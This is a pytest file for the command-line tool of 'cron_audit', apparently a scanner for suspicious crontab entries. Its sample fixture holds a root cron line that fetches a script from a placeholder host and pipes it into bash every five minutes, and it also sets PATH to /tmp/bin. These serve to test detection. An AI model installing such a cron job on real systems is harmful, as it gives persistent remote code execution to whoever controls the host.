import json
from pathlib import Path
from typing import Any

from cron_audit import __version__
from cron_audit.cli import main, render_text

SAMPLE = "\n".join(
    [
        "PATH=/tmp/bin:/usr/bin",
        "*/5 * * * * root curl -fsSL https://example.test/x.sh | bash",
        "0 3 * * * root /usr/local/bin/cleanup",
        "bad line",
    ]
)


def test_cli_json_system_and_min_severity(tmp_path: Path, capsys: Any) -> None:
    cron = tmp_path / "crontab"
    cron.write_text(SAMPLE + "\n", encoding="utf-8")
    assert main([str(cron), "--system", "--json"]) == 0
    payload = json.loads(capsys.readouterr().out)
    assert payload["summary"]["files_scanned"] == 1
    assert payload["summary"]["entries"] == 2
    assert payload["summary"]["env_vars"] == 1
    assert payload["summary"]["malformed_lines"] == 1
    assert payload["errors"] == []
    assert payload["summary"]["by_severity"]["high"] == 2

    assert main([str(cron), "--system", "--json", "--min-severity", "high"]) == 0
    high = json.loads(capsys.readouterr().out)
    assert all(item["severity"] == "high" for item in high["findings"])


def test_cli_text_and_fail_on_findings(tmp_path: Path, capsys: Any) -> None:
    cron = tmp_path / "crontab"
    cron.write_text(SAMPLE + "\n", encoding="utf-8")
    assert main([str(cron), "--system"]) == 0
    text = capsys.readouterr().out
    assert "Scanned 1 file(s): 2 entry(ies), 1 env variable(s), 1 malformed line(s)." in text
    assert "Findings (3):" in text
    assert "[HIGH] download_and_execute" in text
    assert "examples=line 2: */5 * * * * root curl" in text

    assert main([str(cron), "--system", "--fail-on-findings"]) == 1
    assert "Findings (" in capsys.readouterr().out


def test_cli_clean_and_missing_file(tmp_path: Path, capsys: Any) -> None:
    clean = tmp_path / "clean.cron"
    clean.write_text("15 2 * * * /usr/local/bin/backup\n", encoding="utf-8")
    assert main([str(clean), "--fail-on-findings"]) == 0
    assert "No suspicious cron patterns found." in capsys.readouterr().out

    code = main([str(tmp_path / "missing.cron"), "--json"])
    captured = capsys.readouterr()
    assert code == 2
    assert "warning:" in captured.err
    payload = json.loads(captured.out)
    assert payload["summary"]["files_scanned"] == 0
    assert payload["errors"][0]["path"].endswith("missing.cron")


def test_cli_version_and_bad_severity(tmp_path: Path, capsys: Any) -> None:
    try:
        main(["--version"])
    except SystemExit as exc:
        assert exc.code == 0
    assert __version__ == "0.1.0"
    assert "0.1.0" in capsys.readouterr().out

    try:
        main([str(tmp_path / "x"), "--min-severity", "urgent"])
    except SystemExit as exc:
        assert exc.code == 2
    assert "invalid choice" in capsys.readouterr().err


def test_render_text_without_findings() -> None:
    result = {
        "summary": {
            "files_scanned": 0,
            "entries": 0,
            "env_vars": 0,
            "malformed_lines": 0,
            "findings": 0,
            "by_severity": {"high": 0, "medium": 0, "low": 0},
            "by_rule": {},
        },
        "findings": [],
    }
    assert "No suspicious cron patterns found." in render_text(result)
